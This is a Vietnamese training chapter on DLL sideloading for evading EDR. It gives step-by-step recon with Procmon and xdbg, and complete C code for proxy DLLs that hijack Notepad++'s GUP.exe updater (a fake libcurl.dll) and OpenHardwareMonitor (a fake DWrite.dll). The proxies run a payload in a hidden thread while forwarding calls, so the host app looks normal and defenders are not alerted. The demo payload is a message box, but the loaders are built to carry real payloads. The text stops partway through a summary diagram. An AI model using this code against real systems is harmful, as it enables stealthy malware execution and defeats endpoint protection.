# CHƯƠNG 3: DLL SIDELOADING

## CCD-B Training Program — Module 05: Basic Evasion Strategies for EDR

---

## 3.1 Giới Thiệu DLL Sideloading

### 3.1.1 DLL Sideloading là gì?

**DLL Sideloading** là phương pháp lạm dụng **thứ tự tìm kiếm DLL** (Dynamic-link library search order) mà hệ điều hành sử dụng khi một chương trình cố gắng load một DLL lúc runtime.

#### Bản chất kỹ thuật

Khi một chương trình (ví dụ: `msdtc.exe`) cần load một DLL (ví dụ: `bcrypt.dll`), Windows sẽ tìm kiếm DLL theo một **thứ tự ưu tiên** nhất định. Nếu attacker đặt một DLL giả mạo cùng tên vào vị trí có ưu tiên cao hơn, chương trình sẽ load DLL giả mạo thay vì DLL gốc.

#### Ví dụ minh họa

- **Trường hợp bình thường:** `msdtc.exe` nằm trong `C:\Windows\System32`, nó load `bcrypt.dll` từ `C:\Windows\System32` (cùng thư mục).
- **Trường hợp Sideloading:** Copy `msdtc.exe` ra folder mới (ví dụ: `Desktop\New folder`), rồi đặt một file `bcrypt.dll` giả mạo vào đó → `msdtc.exe` sẽ load `bcrypt.dll` giả mạo từ thư mục hiện tại thay vì từ System32.

**Tại sao?** Vì trong DLL Search Order, **thư mục chứa file exe** luôn được ưu tiên cao hơn `C:\Windows\System32`.

---

### SafeDllSearchMode

**SafeDllSearchMode** là tính năng bảo mật của Windows, được **bật mặc định từ Windows 10**, nhằm thay đổi thứ tự tìm kiếm DLL — đẩy "current directory" xuống thấp hơn trong thứ tự tìm kiếm.

#### Thứ tự tìm kiếm DLL khi SafeDllSearchMode BẬT

```
┌─────────────────────────────────────────────────────┐
│                    EXE cần load DLL                  │
└──────────────────────┬──────────────────────────────┘
                       │
                       ▼
              ┌─────────────────┐
          1.  │  \KnownDLLs\    │  ← Registry cache
              └────────┬────────┘
                       ▼
              ┌─────────────────────────────┐
          2.  │ Thư mục chứa file .exe      │  ← Folder chứa executable
              └────────┬────────────────────┘
                       ▼
              ┌─────────────────────────────┐
          3.  │ C:\Windows\System32         │
              └────────┬────────────────────┘
                       ▼
              ┌─────────────────────────────┐
          4.  │ 16-bit system folder        │
              └────────┬────────────────────┘
                       ▼
              ┌─────────────────────────────┐
          5.  │ C:\Windows                  │
              └────────┬────────────────────┘
                       ▼
              ┌─────────────────────────────┐
          6.  │ Current directory           │  ← Bị đẩy xuống đây
              └────────┬────────────────────┘
                       ▼
              ┌─────────────────────────────┐
          7.  │ %PATH%                      │
              └─────────────────────────────┘
```

#### Phân biệt hai khái niệm quan trọng

| Khái niệm | Giải thích |
|---|---|
| **Folder chứa exe** (The folder from which the application is loaded) | Thư mục chứa file .exe — cố định, không đổi |
| **Current folder** (Current directory) | Thư mục mà ứng dụng đang hoạt động — có thể thay đổi lúc runtime |

**Điểm mấu chốt:** Dù SafeDllSearchMode bật, **folder chứa exe** vẫn ở vị trí cao (thứ 2), nên sideloading vẫn hoạt động nếu ta đặt DLL giả vào cùng thư mục với exe.

---

### Ưu điểm của DLL Sideloading

1. **Ảnh hưởng phạm vi rộng** — Rất nhiều ứng dụng legitimate có thể bị khai thác
2. **Bypass EDR** — DLL sideloading nhắm vào binary đã ký (signed), nên payload chạy từ tiến trình legitimate → Security solutions ít nghi ngờ hơn
3. **Persistence** — Có thể dùng để duy trì truy cập nếu ứng dụng bị sideload được chạy thường xuyên (startup, scheduled task, v.v.)

---

## 3.1.2 Tìm Ứng Dụng Vulnerable

### Quy trình sử dụng Process Monitor (Procmon)

#### Bước 1: Chọn ứng dụng mục tiêu

Có thể chọn bất kỳ ứng dụng nào — từ built-in Microsoft đến third-party. Ví dụ trong tài liệu: `msdtc.exe`.

#### Bước 2: Mở Process Monitor và thiết lập Filter

```
┌───────────────────────────────────────────────────────┐
│              Process Monitor Filter                    │
├───────────────────────────────────────────────────────┤
│  Process Name  │  is  │ msdtc.exe │ then Include      │
├───────────────────────────────────────────────────────┤
│  Các filter loại bỏ noise:                            │
│  • Process Name is Procmon.exe      → Exclude         │
│  • Process Name is Procexp.exe      → Exclude         │
│  • Process Name is Autoruns.exe     → Exclude         │
│  • Process Name is System           → Exclude         │
│  • Operation begins with IRP_MJ_    → Exclude         │
│  • Operation begins with FASTIO_    → Exclude         │
│  • Result begins with FAST IO       → Exclude         │
└───────────────────────────────────────────────────────┘
```

#### Bước 3: Copy exe vào folder mới rỗng và chạy

Copy `msdtc.exe` vào thư mục mới rỗng, rồi chạy nó. Lưu ý: chỉ ghi nhận các event liên quan đến **File System** và **Process and Threads**.

#### Bước 4: Lọc các event NAME NOT FOUND

Thêm filter mới:

```
Result  │  is  │  NAME NOT FOUND  │  then Include
```

Kết quả: thấy `msdtc.exe` đang tìm kiếm rất nhiều DLL trong thư mục hiện tại nhưng không tìm thấy → đây là các **DLL có thể sideload**.

```
┌───────────────────────────────────────────────────────────────────────┐
│  Process     │  Operation   │  Path                        │ Result  │
├──────────────┼──────────────┼──────────────────────────────┼─────────┤
│  msdtc.exe   │  CreateFile  │  ...\New folder\MSVCR71.dll  │ NAME    │
│  msdtc.exe   │  CreateFile  │  ...\New folder\MTXCLU.DLL   │ NOT     │
│  msdtc.exe   │  CreateFile  │  ...\New folder\RESUTILS.DLL │ FOUND   │
│  msdtc.exe   │  CreateFile  │  ...\New folder\CLUSAPI.dll  │         │
│  msdtc.exe   │  CreateFile  │  ...\New folder\msdtcVSp...  │         │
│  msdtc.exe   │  CreateFile  │  ...\New folder\COMRES.DLL   │         │
│  ...         │  ...         │  ...                         │         │
└───────────────────────────────────────────────────────────────────────┘
```

---

### Chọn DLL phù hợp để Sideload

#### Nguyên tắc chọn DLL

```
                    ┌─────────────────────────────┐
                    │  Danh sách DLL NAME NOT FOUND│
                    └──────────┬──────────────────┘
                               │
                    ┌──────────▼──────────────────┐
                    │ DLL có export functions      │
              ┌─────┤ mà exe cần gọi không?       │
              │     └──────────┬──────────────────┘
              │                │
         ┌────▼────┐    ┌─────▼──────┐
         │   CÓ    │    │  KHÔNG     │
         │         │    │            │
         ▼         │    ▼            │
  Cần proxy        │  DLL đơn giản  │
  forwarding       │  (chỉ DllMain) │
  + export func    │                │
         │         │         │      │
         ▼         │         ▼      │
  Phức tạp hơn     │  Dễ nhất       │
  nhưng ổn định    │                │
  hơn              │                │
  └────────────────┴────────────────┘
```

**Tránh** DLL mà payload sử dụng các hàm exported từ DLL đó. Ví dụ: nếu payload cần `BCryptEncrypt` từ `bcrypt.dll`, thì KHÔNG sideload `bcrypt.dll`.

---

### Bước 6-8: Thử nghiệm DLL đơn giản

#### Tạo DLL test đơn giản

```c
// Our sample custom DLL
#include <Windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
        MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

**Giải thích code:**
- `DllMain` — entry point của mọi DLL, được gọi khi DLL load/unload
- `DLL_PROCESS_ATTACH` — event khi DLL được load vào process
- `MessageBoxA` — hiện popup để xác nhận DLL đã được sideload thành công
- Compile DLL này, đặt tên là `CLUSAPI.dll`, copy vào cùng thư mục với `msdtc.exe`

#### Kết quả: Lỗi!

Khi chạy `msdtc.exe`, DLL giả mạo CLUSAPI.dll được load (Procmon xác nhận), nhưng **payload không chạy được**. Lý do:
- `msdtc.exe` cần load `msdtctm.dll` trước, mà `CLUSAPI.dll` lại thỏa mãn yêu cầu DLL requirements
- Dùng DLL có dependency phức tạp → cần map thêm DLL gốc → không lý tưởng

#### Tìm DLL phù hợp hơn

Hai DLL load thành công mà không lỗi: **`msdtcVSplres.dll`** và **`COMRES.DLL`**

Đặc điểm: hai DLL này **không có exported functions** → payload nên thực thi trong `DllMain`.

---

## DLL Loader Lock

### Vấn đề Loader Lock là gì?

```
┌─────────────────────────────────────────────────────────────────┐
│                        Loader Lock                              │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  Khi DLL được load, DllMain chạy trong synchronized lock        │
│  (tương tự EnterCriticalSection)                                │
│                                                                 │
│  ┌─────────────────────────────────────────────────────┐        │
│  │  example.exe cần load: A.dll, B.dll, C.dll          │        │
│  │                                                     │        │
│  │  Timeline:                                          │        │
│  │  ┌──────────┐                                       │        │
│  │  │ A.dll    │ ← DllMain chạy (LOCK giữ)            │        │
│  │  │ DllMain  │    B.dll và C.dll PHẢI ĐỢI            │        │
│  │  └────┬─────┘                                       │        │
│  │       │ Nếu A.dll delay/block ở đây...              │        │
│  │       │                                             │        │
│  │  ┌────▼─────┐                                       │        │
│  │  │ B.dll    │ ← Không bao giờ được load!            │        │
│  │  │ BLOCKED  │                                       │        │
│  │  └──────────┘                                       │        │
│  │  ┌──────────┐                                       │        │
│  │  │ C.dll    │ ← Cũng không được load!               │        │
│  │  │ BLOCKED  │                                       │        │
│  │  └──────────┘                                       │        │
│  └─────────────────────────────────────────────────────┘        │
│                                                                 │
│  HẬU QUẢ: Nếu shellcode trong DllMain phụ thuộc vào B.dll      │
│  hoặc C.dll → shellcode KHÔNG THỂ chạy!                        │
│                                                                 │
│  GIẢI PHÁP: Thực thi payload từ EXPORTED FUNCTION,             │
│  không phải DllMain                                             │
└─────────────────────────────────────────────────────────────────┘
```

**Kết luận quan trọng:** Nên thực thi payload từ **exported function** của DLL, không phải từ `DllMain`, để tránh Loader Lock deadlock.

---

### Tìm DLL mới phù hợp

Vì `msdtcVSplres.dll` và `COMRES.DLL` không có exported functions → không lý tưởng.

Thử với `msdtctm.dll` — khi sideload và chạy, `msdtc.exe` báo lỗi vì cần hàm `DtcMainExt`.

#### Dùng xdbg debugger để tìm hàm target

1. Mở `msdtc.exe` gốc (từ `C:\Windows\System32`) trong xdbg
2. Chọn `msdtctm.dll` trong Symbols
3. Đặt breakpoint tại tất cả exported functions
4. Resume execution → breakpoint dừng tại `!msdtctm.DtcMainExt`

→ Hàm **`DtcMainExt`** chính là hàm mà `msdtc.exe` gọi từ `msdtctm.dll`.

#### Tạo DLL với exported function DtcMainExt

```c
#include <Windows.h>

extern __declspec(dllexport) PVOID DtcMainExt() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
    return NULL;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

**Giải thích:**
- `extern __declspec(dllexport)` — đánh dấu hàm là **exported** (có thể gọi từ bên ngoài DLL)
- `DtcMainExt()` — tên hàm phải khớp chính xác với tên mà exe import
- `DllMain` — để trống, không làm gì → tránh Loader Lock
- Payload (MessageBox) chạy khi `msdtc.exe` gọi `DtcMainExt()`

---

### Exporting bằng Ordinal Number

#### Vấn đề

Khi compile DLL ở trên và test → vẫn lỗi! Lý do: `msdtc.exe` import `DtcMainExt` **bằng ordinal number** (số thứ tự), **không phải bằng tên**.

Kiểm tra IAT (Import Address Table) của `msdtc.exe`:

```
MSDTCTM.dll
    140008098  Import Address Table
    140008C28  Import Name Table
            0  time date stamp
            0  Index of first forwarder reference

            Ordinal    4         ← Import bằng ordinal 4, không phải tên!
```

#### Giải pháp: Module Definition File (.def)

Tạo file `.def` trong Visual Studio:
1. Right-click `Source Files` → `Add` → `New Item`
2. Chọn `Visual C++` → `Code` → `Module Definition File (.def)`
3. Nội dung file `.def`:

```def
EXPORTS
    DtcMainExt @4
```

**Giải thích:**
- `DtcMainExt` — tên hàm exported
- `@4` — ordinal number = 4, khớp với ordinal mà `msdtc.exe` dùng để import

#### Kết quả

Compile DLL, rename thành `msdtctm.dll`, đặt cùng thư mục `msdtc.exe` → chạy thành công! MessageBox "This DLL is Side-Loaded!" hiện lên.

---

## 3.2 Practical DLL Sideloading Example (GUP.exe)

### 3.2.1 Tại sao cần dùng Third-Party App?

**Vấn đề với system binary:** `msdtc.exe` là binary hệ thống từ `C:\Windows\System32`. Khi EDR phát hiện `msdtc.exe` chạy từ vị trí bất thường (ví dụ: Desktop), nó sẽ cảnh báo.

**Giải pháp:** Sideload vào ứng dụng **third-party có chữ ký hợp lệ** (signed) → ít bị EDR nghi ngờ hơn khi chạy từ vị trí khác.

### 3.2.2 Sideloading GUP.exe

#### GUP.exe là gì?

- **GUP** (Generic Updater) — component của dự án **WinGUp**
- Là **updater** của **Notepad++** — chịu trách nhiệm download update packages
- Dùng thư viện **cURL** (libcurl) để kết nối internet
- Nằm tại: `C:\Program Files\Notepad++\updater\`

#### Các file trong thư mục updater

| File | Kích thước | Mô tả |
|---|---|---|
| `GUP.exe` | 819 KB | Updater executable |
| `libcurl.dll` | 667 KB | Thư viện cURL |
| `gup.xml` | 5 KB | File cấu hình |

#### Bước 1: Dùng Procmon tìm DLL vulnerable

Copy `GUP.exe` vào folder mới → chạy → filter `NAME NOT FOUND`:

Kết quả: `GUP.exe` tìm kiếm `libcurl.dll` theo DLL Search Order → `NAME NOT FOUND` ở nhiều thư mục.

#### Bước 2: Tạo DLL test đơn giản

```c
#include <Windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
        MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Compile → rename thành `libcurl.dll` → đặt cùng thư mục `GUP.exe`.

#### Kết quả: DLL loaded nhưng lỗi!

Procmon xác nhận DLL giả mạo đã load, nhưng:
- MessageBox không hiện
- Error: `GUP.exe` không resolve được hàm `curl_easy_setopt`

**Nguyên nhân:** `GUP.exe` import các hàm từ `libcurl.dll`:
```
Dump of file .\GUP.exe
Section contains the following imports:
  libcurl.dll
      D  curl_easy_setopt
      0  curl_easy_cleanup
      4  curl_easy_init
      9  curl_easy_perform
```

→ DLL giả mạo phải **export đủ các hàm** mà `GUP.exe` cần.

---

### Investigating the Error — Tìm Target Function

#### Dùng xdbg debugger

1. Mở `GUP.exe` gốc (từ `C:\Program Files\Notepad++\updater`) trong xdbg
2. Đặt breakpoint tại tất cả exported functions của `libcurl.dll`
3. Resume execution → breakpoint dừng tại **`curl_easy_init`**

→ `curl_easy_init` là hàm đầu tiên được gọi → **target function** cho payload execution.

---

### Creating a Custom Libcurl DLL

#### Code DLL với tất cả exported functions

```c
#include <Windows.h>

extern __declspec(dllexport) PVOID curl_easy_init() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
    return NULL;
}

extern __declspec(dllexport) PVOID curl_easy_setopt() {
    return NULL;
}

extern __declspec(dllexport) PVOID curl_easy_cleanup() {
    return NULL;
}

extern __declspec(dllexport) PVOID curl_easy_perform() {
    return NULL;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

**Giải thích:**
- Export **tất cả 4 hàm** mà `GUP.exe` import: `curl_easy_init`, `curl_easy_setopt`, `curl_easy_cleanup`, `curl_easy_perform`
- Payload (MessageBox) đặt trong `curl_easy_init` vì đó là hàm được gọi đầu tiên
- Các hàm còn lại chỉ `return NULL` — đủ để không crash
- `DllMain` để trống → tránh Loader Lock

#### Deploy và test

Cần đặt vào cùng thư mục:
- `GUP.exe` (copy từ Notepad++)
- `libcurl.dll` (custom DLL vừa compile)
- `gup.xml` (cần thiết, nếu không GUP.exe sẽ crash)

**Kết quả:** MessageBox "This DLL is Side-Loaded!" hiện lên → Sideloading thành công!

---

### Optional: Export bằng Ordinal

Tạo file `.def` để replicate ordinal number của `curl_easy_init` trong `libcurl.dll` gốc:

```def
LIBRARY
EXPORTS
    curl_easy_init @5    ; "curl_easy_init" is exported with ordinal 5
```

---

## 3.2.3 DLL Proxying

### Vấn đề: Process terminate sau khi payload chạy

Sau khi `curl_easy_init` giả mạo chạy xong (thực thi payload), `GUP.exe` **terminate** vì:
- Hàm `curl_easy_init` giả không trả về kết quả đúng
- Các hàm cURL tiếp theo (`curl_easy_setopt`, v.v.) cũng không hoạt động
- → Người dùng nhận ra phần mềm không chạy đúng → bị phát hiện!

### Giải pháp: DLL Proxying

**Bản chất:** DLL giả mạo đóng vai trò **trung gian (proxy)** — vừa chạy payload, vừa chuyển tiếp (forward) các lời gọi hàm đến DLL gốc.

```
┌───────────────────────────────────────────────────────────────────────┐
│                        DLL Proxying Flow                             │
│                                                                      │
│   ┌──────────┐    "curl_easy_setopt"    ┌─────────────────┐          │
│   │          │ ───────────────────────► │                 │          │
│   │ GUP.exe  │                          │  Custom         │          │
│   │          │ ◄─────────────────────── │  libcurl.dll    │          │
│   │          │   return kết quả         │  (proxy)        │          │
│   └──────────┘                          │                 │          │
│                                         │  ┌────────────┐ │          │
│                                         │  │ Forward tới│─┼─────┐   │
│                                         │  │ DLL gốc    │ │     │   │
│                                         │  └────────────┘ │     │   │
│                                         └─────────────────┘     │   │
│                                                                  │   │
│   ┌──────────────────────────────────────────────────────────────┐│  │
│   │  "curl_easy_init" call → KHÁC!                              ││  │
│   │                                                              ││  │
│   │  1. CreateThread(RunPayload) → chạy payload trong thread mới││  │
│   │  2. LoadLibrary("gup.dll")  → load DLL gốc (đã rename)     ││  │
│   │  3. GetProcAddress("curl_easy_init") → tìm hàm gốc         ││  │
│   │  4. Gọi hàm gốc → trả kết quả cho GUP.exe                 ││  │
│   │                                                              ││  │
│   │  → GUP.exe chạy BÌNH THƯỜNG + payload cũng chạy!           ││  │
│   └──────────────────────────────────────────────────────────────┘│  │
│                                                                      │
│        ┌──────────────────┐                                          │
│        │ Original         │ ← Đã rename từ libcurl.dll → gup.dll    │
│        │ libcurl.dll      │                                          │
│        │ (tên mới:        │                                          │
│        │  gup.dll)        │                                          │
│        └──────────────────┘                                          │
└───────────────────────────────────────────────────────────────────────┘
```

### Building The DLL Proxy

#### Bước 1: Rename DLL gốc

Rename `libcurl.dll` gốc thành `gup.dll` (hoặc tên khác). Đặt trong cùng thư mục.

#### Bước 2: Dùng #pragma comment(linker) để forward

```c
#pragma comment(linker, "/export:curl_easy_setopt=gup.curl_easy_setopt,@14")
#pragma comment(linker, "/export:curl_easy_cleanup=gup.curl_easy_cleanup,@1")
#pragma comment(linker, "/export:curl_easy_perform=gup.curl_easy_perform,@10")
```

**Giải thích cú pháp:**
```
/export:TÊN_HÀM_EXPORT = TÊN_DLL_GỐC.TÊN_HÀM_THẬT, @ORDINAL
```

- `gup` — tên DLL gốc (đã rename thành `gup.dll`)
- `@14`, `@1`, `@10` — ordinal number của từng hàm trong DLL gốc (xem bằng PeBear)

**Lưu ý:** `curl_easy_init` **KHÔNG** được forward vì đó là **target function** (nơi chạy payload). Forward nó sẽ khiến payload không chạy.

#### Bước 3: Build hàm curl_easy_init với proxy thủ công

```c
VOID RunPayload() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
}

typedef PVOID(WINAPI* fncurl_easy_init)();    // https://curl.se/libcurl/c/curl_easy_init.html

extern __declspec(dllexport) PVOID curl_easy_init() {
    HANDLE          hModule          = NULL;
    fncurl_easy_init pcurl_easy_init = NULL;

    // Running the payload
    CreateThread(NULL, 0x00, RunPayload, NULL, 0x00, NULL);

    // Running the original 'curl_easy_init' function
    if (!(hModule = LoadLibrary(L"gup.dll")))
        return NULL;

    if (!(pcurl_easy_init = (fncurl_easy_init)GetProcAddress(hModule, "curl_easy_init")))
        return NULL;

    return pcurl_easy_init();
}
```

**Giải thích chi tiết:**

| Dòng code | Giải thích |
|---|---|
| `CreateThread(..., RunPayload, ...)` | Chạy payload trong **thread riêng** → tránh block `curl_easy_init` |
| `LoadLibrary(L"gup.dll")` | Load DLL gốc (đã rename thành `gup.dll`) |
| `GetProcAddress(hModule, "curl_easy_init")` | Tìm địa chỉ hàm `curl_easy_init` gốc |
| `return pcurl_easy_init()` | Gọi hàm gốc, trả kết quả cho `GUP.exe` |

**Tại sao dùng `CreateThread`?**
- Payload chạy song song, không block `curl_easy_init`
- `GUP.exe` nhận kết quả `curl_easy_init` nhanh chóng → chạy bình thường
- Người dùng thấy GUP hoạt động bình thường (hiện update dialog) → không nghi ngờ

---

### Complete DLL Proxy Code

```c
#include <Windows.h>

// Forward 3 hàm còn lại đến DLL gốc (gup.dll)
#pragma comment(linker, "/export:curl_easy_setopt=gup.curl_easy_setopt,@14")
#pragma comment(linker, "/export:curl_easy_cleanup=gup.curl_easy_cleanup,@1")
#pragma comment(linker, "/export:curl_easy_perform=gup.curl_easy_perform,@10")

// Payload function
VOID RunPayload() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
}

// Function pointer type cho curl_easy_init gốc
typedef PVOID(WINAPI* fncurl_easy_init)();

// Target function - vừa chạy payload, vừa forward đến hàm gốc
extern __declspec(dllexport) PVOID curl_easy_init() {
    HANDLE           hModule          = NULL;
    fncurl_easy_init pcurl_easy_init  = NULL;

    // Running the payload (trong thread riêng)
    CreateThread(NULL, 0x00, RunPayload, NULL, 0x00, NULL);

    // Running the original 'curl_easy_init' function
    if (!(hModule = LoadLibrary(L"gup.dll")))
        return NULL;

    if (!(pcurl_easy_init = (fncurl_easy_init)GetProcAddress(hModule, "curl_easy_init")))
        return NULL;

    return pcurl_easy_init();
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

#### Demo kết quả

Compile DLL → rename thành `libcurl.dll` → đặt cùng folder với:
- `GUP.exe`
- `gup.dll` (DLL gốc libcurl.dll đã rename)
- `gup.xml`

Chạy `GUP.exe`:
- GUP hiện dialog update bình thường ("An update package is available...")
- Đồng thời hiện MessageBox "This DLL is Side-Loaded!" → **Payload chạy thành công + ứng dụng hoạt động bình thường!**

---

## 3.3 DLL Sideloading Để Bypass EDR

### 3.3.1 Tại sao DLL Sideloading hiệu quả chống EDR?

```
┌─────────────────────────────────────────────────────────┐
│          EDR Scanning Behavior                          │
├─────────────────────────────────────────────────────────┤
│                                                         │
│  ┌─────────┐                                            │
│  │  .EXE   │ ← EDR scan KỸ: static analysis,          │
│  │  files  │   behavioral monitoring, signature check   │
│  └─────────┘   → Dễ phát hiện malicious EXE             │
│                                                         │
│  ┌─────────┐                                            │
│  │  .DLL   │ ← EDR scan ÍT hơn vì:                    │
│  │  files  │   • Scan tất cả DLL → performance issues   │
│  └─────────┘   • Mỗi process load hàng chục DLL        │
│                • Multiple processes = hàng trăm DLL     │
│                • EDR chưa thích ứng tốt với DLL scan    │
│                                                         │
│  → DLL sideloading khai thác điểm yếu này!             │
└─────────────────────────────────────────────────────────┘
```

### 3.3.2 Sideloading OpenHardwareMonitor.exe

#### OpenHardwareMonitor là gì?

- Phần mềm **open-source miễn phí**
- Monitor: nhiệt độ, tốc độ quạt, điện áp, tải, clock speed
- Là ứng dụng **third-party signed** → ít bị EDR nghi ngờ

#### Các file trong thư mục OpenHardwareMonitor

| File | Kích thước |
|---|---|
| `Aga.Controls.dll` | 143 KB |
| `OpenHardwareMonitor.exe` | 482 KB |
| `OpenHardwareMonitorLib.dll` | 305 KB |
| `OxyPlot.dll` | 290 KB |
| `OxyPlot.WindowsForms.dll` | 21 KB |

#### Dùng Procmon tìm DLL vulnerable

Filter `NAME NOT FOUND` cho `OpenHardwareMonitor.exe`:

Các DLL cần quan tâm (tìm thấy trong local directory):
- `profapi.dll`
- `cryptsp.dll`
- `cryptbase.dll`
- `windowscodecs.dll`
- **`DWrite.dll`** ← Được chọn vì đơn giản và trực tiếp nhất

#### Investigating DWrite.dll

1. `DWrite.dll` không có trong local directory → `NAME NOT FOUND` khi `CreateFile`
2. Mở `OpenHardwareMonitor.exe` trong xdbg
3. Đặt breakpoint tại tất cả exported functions của `DWrite.dll`
4. **Lưu ý:** `DWrite.dll` **không load ngay** khi exe khởi động → cần resume execution qua entry point
5. Breakpoint hit tại **`DWriteCreateFactory`** → đây là target function

#### Tạo Custom DWrite.dll

```c
// Custom DWrite.dll
#include <Windows.h>

extern __declspec(dllexport) PVOID DWriteCreateFactory() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
    return NULL;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

**Kết quả:** Payload chạy, nhưng `OpenHardwareMonitor.exe` **terminate** vì `DWriteCreateFactory` giả không trả kết quả đúng.

---

### Proxying DWriteCreateFactory

#### Bước 1: Copy DLL gốc và rename

Copy `C:\Windows\System32\DWrite.dll` vào cùng thư mục → rename thành `Aga.Monitor.dll`.

#### Bước 2: Xác định function signature

Tra Microsoft Documentation:
```c
extern __declspec(dllexport) HRESULT DWriteCreateFactory(
    IN enum DWRITE_FACTORY_TYPE factoryType,
    IN REFIID iid,
    OUT IUnknown** factory
) {}
```

**Lưu ý:** `DWriteCreateFactory` là target function (chạy payload) → **không thể dùng `#pragma comment(linker)` để forward** → phải forward thủ công bằng `LoadLibrary` + `GetProcAddress`.

#### Bước 3: Code DLL proxy hoàn chỉnh

```c
#include <Windows.h>

// Function pointer type khớp signature gốc
typedef HRESULT(WINAPI* fnDWriteCreateFactory)(
    IN enum DWRITE_FACTORY_TYPE factoryType,
    IN REFIID iid,
    OUT IUnknown** factory
);

// Payload function
VOID PayloadRunningFunc() {
    MessageBoxA(NULL, "This DLL is Side-Loaded!", "Success!", MB_OK | MB_ICONEXCLAMATION);
}

// Target function - proxy DWriteCreateFactory
extern __declspec(dllexport) HRESULT DWriteCreateFactory(
    IN enum DWRITE_FACTORY_TYPE factoryType,
    IN REFIID iid,
    OUT IUnknown** factory
) {
    HANDLE                hModule                     = NULL;
    fnDWriteCreateFactory pOringinalDWriteCreateFactory = NULL;

    // Running the payload in a separate thread
    CreateThread(NULL, 0x00, PayloadRunningFunc, NULL, 0x00, NULL);

    // Resolving the original "DWriteCreateFactory" function address
    if (!(hModule = LoadLibrary(L"Aga.Monitor.dll")))
        return E_ABORT;

    if (!(pOringinalDWriteCreateFactory = (fnDWriteCreateFactory)GetProcAddress(hModule,
        "DWriteCreateFactory")))
        return E_ABORT;

    // Calling the original "DWriteCreateFactory" function, and returning its output
    return pOringinalDWriteCreateFactory(factoryType, iid, factory);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason)
    {
    case DLL_PROCESS_ATTACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

**Giải thích chi tiết:**

| Thành phần | Giải thích |
|---|---|
| `fnDWriteCreateFactory` typedef | Khai báo function pointer khớp **chính xác** signature của hàm gốc |
| `CreateThread(PayloadRunningFunc)` | Chạy payload trong thread riêng → không block |
| `LoadLibrary(L"Aga.Monitor.dll")` | Load DLL gốc (DWrite.dll đã rename) |
| `GetProcAddress(..., "DWriteCreateFactory")` | Tìm hàm gốc |
| `return pOringinalDWriteCreateFactory(factoryType, iid, factory)` | Gọi hàm gốc với **cùng tham số** → trả kết quả cho OpenHardwareMonitor |
| Trả `E_ABORT` nếu lỗi | Thay vì NULL (vì return type là HRESULT) |

#### Demo kết quả

Thư mục cuối cùng chứa:
- `OpenHardwareMonitor.exe`
- `OpenHardwareMonitorLib.dll` (DLL gốc của app)
- `DWrite.dll` (custom DLL proxy)
- `Aga.Monitor.dll` (DWrite.dll gốc đã rename)
- `Aga.Controls.dll`, `OxyPlot.dll`, `OxyPlot.WindowsForms.dll`

Chạy → **MessageBox "This DLL is Side-Loaded!" hiện lên** VÀ **OpenHardwareMonitor chạy bình thường** (hiện các sensor values).

---

## Tổng kết — Quy trình DLL Sideloading hoàn chỉnh

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  COMPLETE DLL SIDELOADING WORKFLOW                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PHASE 1: RECONNAISSANCE                                               │
│  ┌──────────────────────────────────────────────────────────┐           │
│  │ 1. Chọn target app (ưu tiên third-party signed)         │           │
│  │ 2. Copy exe vào folder mới                              │           │
│  │ 3. Procmon → Filter NAME NOT FOUND                       │           │
│  │ 4. Liệt kê DLL candidates                               │           │
│  └────────────────────────┬─────────────────────────────────┘           │
│                           ▼                                             │
│  PHASE 2: ANALYSIS                                                      │
│  ┌──────────────────────────────────────────────────────────┐           │
│  │ 5. Chọn DLL target (tránh DLL payload cần)              │           │
│  │ 6. xdbg → Tìm exported function được gọi                │           │
│  │ 7. dumpbin → Kiểm tra import by name hay ordinal        │           │
│  │ 8. PeBear → Lấy ordinal numbers cho proxy               │           │
│  └────────────────────────┬─────────────────────────────────┘           │
│                           ▼                                             │
